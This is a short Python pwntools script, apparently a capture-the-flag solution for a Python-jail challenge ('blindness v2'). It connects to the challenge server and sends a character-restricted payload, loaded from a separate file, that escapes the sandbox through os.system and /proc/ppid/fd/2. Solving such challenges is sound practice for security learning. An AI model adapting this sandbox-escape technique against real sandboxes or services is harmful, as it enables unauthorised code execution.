#!/usr/bin/env python3
"""blindness v2 (pyjail) — blind sandbox escape via os.system + /proc/ppid/fd/2"""
from pwn import *
from pathlib import Path

HOST = args.HOST or "challs.pyjail.club"
PORT = int(args.PORT or 24747)

# Prefer pre-generated payload (built for Python 3.14.6 docs)
payload_path = Path(__file__).with_name("payload.txt")
if not payload_path.exists():
    from gen_payload import build_payload
    payload_path.write_text(build_payload())

payload = payload_path.read_bytes()
assert all(i in b"()._abcdefghijklmnopqrstuvwxyz \n\t\r" for i in payload)

r = remote(HOST, PORT)
r.recvuntil(b"blindness > ")
r.sendline(payload)
print(r.recvall(timeout=5).decode(errors="replace"))
